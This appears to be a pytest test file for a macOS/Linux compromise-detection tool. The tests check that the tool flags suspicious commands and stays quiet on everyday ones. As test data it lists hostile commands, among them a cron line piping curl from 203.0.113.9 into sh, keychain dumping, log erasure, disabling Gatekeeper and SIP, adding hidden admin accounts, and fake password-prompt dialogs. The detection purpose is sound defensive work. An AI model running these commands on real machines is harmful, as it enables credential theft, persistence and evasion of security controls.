        assert any("/Users/bob is a link to" in n for n in mac(tmp_path, ("file:/Users/bob", "link", "a link, not followed", "/Volumes/Big/bob"))["notes"])

    def test_cron_hooks_login_items_and_a_folder_that_was_refused(self, tmp_path):
        items = "#1:\n   Name: upd\n   URL: (null)\n   Executable Path: /Users/Shared/upd\n#2:\n   Name: Good\n   Executable Path: /Applications/Good.app/x"
        h = mac(tmp_path, ("file:/private/var/at/tabs/ann", "read", "", b"*/5 * * * * curl http://203.0.113.9/a | sh\n"), ("live:hooks", "read", "", "LoginHook /Library/x.sh"), ("live:background", "read", "", items),
                ("file:/private/var/at/jobs", "denied", "macOS did not let this folder be read", ""))
        assert sorted(kinds(h)) == ["odd place", "runs by itself", "runs by itself"] and any("/var/at/jobs: macOS did not let" in n for n in h["notes"]) and "2 entries on macOS's own list" in str(h["live"]["facts"])


class TestCommands:
    @pytest.mark.parametrize("command,sign", [("sudo log erase --all", "tracks"), ("sudo spctl --master-disable", "watchers off"), ("csrutil disable", "watchers off"), ("security dump-keychain -d login.keychain", "credentials"), ("security find-generic-password -wa Chrome", "credentials"),
                                              ("cp a.plist ~/Library/LaunchAgents/", "keeps access"), ("sudo dscl . -append /Groups/admin GroupMembership bo", "keeps access"), ("sysadminctl -addUser bo -admin", "keeps access"), ("dseditgroup -o edit -a bo -t user admin", "keeps access"), ("/Users/Shared/upd", "odd place"), ("/private/tmp/x", "odd place"),
                                              ("launchctl load -w ~/Library/LaunchAgents/com.apple.updates.plist", "start entry"), ("sudo launchctl bootstrap system /Library/LaunchDaemons/com.apple.upd.plist", "start entry"), ("launchctl load /Users/Shared/x.plist", "start entry"),
                                              ("xattr -c /tmp/update", "check avoided"), ("sudo xattr -r -d com.apple.quarantine /Users/Shared/upd", "check avoided"), ("xattr -cr '/private/tmp/App.app'", "check avoided"), ("spctl --add /tmp/x", "check avoided"), ("sudo spctl --global-disable", "watchers off"),
                                              ("osascript -e 'display dialog \"macOS wants to make changes\" default answer \"\" with hidden answer'", "asks for a password"), ("osascript -e 'display dialog \"Your password:\" default answer \"\"'", "asks for a password"), ("dscl . -authonly ann hunter2", "asks for a password"),
                                              ("chmod +x /Users/Shared/upd", "prepares a program"), ("chmod u+x \"/Users/Shared/upd\"", "prepares a program"), ("wget -P /tmp http://203.0.113.9/upd", "prepares a program"), ("cd ~/Library/LaunchAgents && launchctl load com.apple.updates.plist", "start entry"), ("osascript -e 'display dialog \"PASSWORD:\" default answer \"\"'", "asks for a password"), ("dscl . -authonly", "asks for a password"), ("curl -so /Users/Shared/upd http://203.0.113.9/upd", "prepares a program"), ("curl http://203.0.113.9:8080/a > /tmp/a", "prepares a program"), ("wget -O /tmp/a 203.0.113.9/a", "prepares a program")])
    def test_what_stands_out_on_a_mac(self, command, sign):
        assert sign in dict(linux.signs(command))

    @pytest.mark.parametrize("command", ["git log erase", "log show --last 1h", "spctl --status", "csrutil status", "security find-identity -v -p codesigning", "security find-generic-password -a x", "dscl . -read /Groups/admin", "ls ~/Library/LaunchAgents/", "brew install jq", "open /Users/Shared", "sudo systemsetup -getremotelogin", "launchctl list",
                                         "launchctl load -w ~/Library/LaunchAgents/homebrew.mxcl.postgresql@16.plist", "launchctl bootstrap gui/501 /Users/ann/Library/LaunchAgents/homebrew.mxcl.redis.plist", "sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.locate.plist", "launchctl kickstart -k gui/501/homebrew.mxcl.redis", "sudo launchctl load /Library/LaunchDaemons/com.example.app.plist",
                                         "xattr -cr /Applications/MarkText.app", "xattr -d com.apple.quarantine ~/Downloads/tool", "xattr -l /tmp/x", "xattr -p com.apple.quarantine /tmp/x", "spctl --assess -v /Applications/X.app", "osascript -e 'display dialog \"The build is done\"'", "osascript -e 'display notification \"ok\"'",
                                         "osascript -e 'display dialog \"Name of the branch:\" default answer \"main\"'", "chmod +x build.sh", "chmod +x /tmp/install.sh", "chmod 644 /Users/Shared/a.txt", "chmod 755 /Users/Shared/company", "chmod a+rwx /Users/Shared/photos", "curl -o /tmp/ip http://100.64.0.3/x", "curl -sS https://x.example.com/ --dns-servers 8.8.8.8 -o /tmp/x", "launchctl unload com.example.plist", "chmod 755 build.sh && ls /Users/Shared/", "curl -so /tmp/a.tgz https://example.org/a.tgz", "curl -o /tmp/a http://10.0.4.9/a", "curl -s 203.0.113.9", "curl -o a.tgz http://203.0.113.9/a.tgz", "dscl . -read /Users/ann"])
    def test_everyday_commands_are_quiet(self, command):
        assert linux.signs(command) == ()


class TestOverSsh:
    def test_the_command(self):
        line = overssh.command("admin@mac-01", system="macos")
        assert line[-2] == "admin@mac-01" and "base64 --decode" in line[-1] and "Linux" in line[-1] and len(line[-1]) < 32000
        assert "base64 -d" in overssh.command("admin@web-01")[-1] and "Darwin" in overssh.command("admin@web-01")[-1]
        with pytest.raises(overssh.Refused):
            overssh.command("admin@mac-01", system="macos", memory="code")

    def test_on_the_page(self, tmp_path):
        want = {"kind": "servers", "macos": "mac-01\nbo@mac-02:2222", "linux_account": "ann", "nothing_excluded": True, "by": "A"}
        got = asked(want)["servers"]
        assert [(r["system"], r["account"], r["host"], r["port"]) for r in got["rows"]] == [("macos", "ann", "mac-01", 0), ("macos", "bo", "mac-02", 2222)]
        with pytest.raises(Refused, match="both lists"):
            asked({**want, "linux": "mac-01"})
        from afa.serverruns import Fence, run
        seen = []

        def collect(target, out, days, port, identity, sudo, system="linux", stop=None, **more):
            seen.append((target, system, sudo, more))
            Path(out).write_bytes(b"AFA-MACOS 1 1.0.0\nS text live:end\nE read \nZ 1\n")
            return {"file": str(out), "sha256": "A", "trouble": []}
        run({**got, "memory": "code", "exclude": ["mac-02"]}, tmp_path / "s", collect=collect, fence=Fence(["mac-02"], addresses=lambda n: ["10.0.0.7"] if n == "mac-01" else ["10.0.0.8"], names=lambda a: []), real=lambda t, p: "")
        assert seen == [("ann@mac-01", "macos", True, {})] and (tmp_path / "s" / "linux" / "mac-01.afa").exists()


def test_the_trail_from_a_mac(tmp_path):
    """An account whose program runs from an odd folder leads on, without a telling command. The same account with an ordinary program leads nowhere."""
    people = ("live:accounts", "read", "", "account ann\nuid 501\nhome /Users/ann\nshell /bin/zsh\nadmins root ann")
    typed = ("file:/Users/ann/.zsh_history", "read", "", b"ls\nssh build@db-7\n")
    h = mac(tmp_path, *running(*ORDINARY, (400, 1, 501, "/Users/Shared/.x/upd", "/Users/Shared/.x/upd")), people, typed)
    assert [(x["host"], x["user"]) for x in h["onward"]] == [("db-7", "ann")]
    assert not mac(tmp_path, *running(*ORDINARY), people, typed)["onward"] and "stood_out" not in h["live"] and "uids" not in h


def test_a_mac_in_a_case(tmp_path):
    a = mac(tmp_path, *running(*ORDINARY, (400, 1, 501, "/Users/Shared/.x/upd", "upd")), log(*TestTheLogs.SAID))
    case = open_case([], linux=[a])
    server, = case.campaign["servers"]
    assert server["system"] == "macOS" and server["leads"] == 3 and any(r["host"] == "mac-9" and "logged in" in r["detail"] for r in case.campaign["timeline"])
    page = render_case_html(case.campaign)
    assert "<h2>Linux and macOS hosts</h2>" in page and "mac-9" in page
    assert linuxlive.is_stream(a["collection"]) and linuxlive.from_a_mac(a["collection"]) and macos.kind_of("/../etc/crontab") == ""
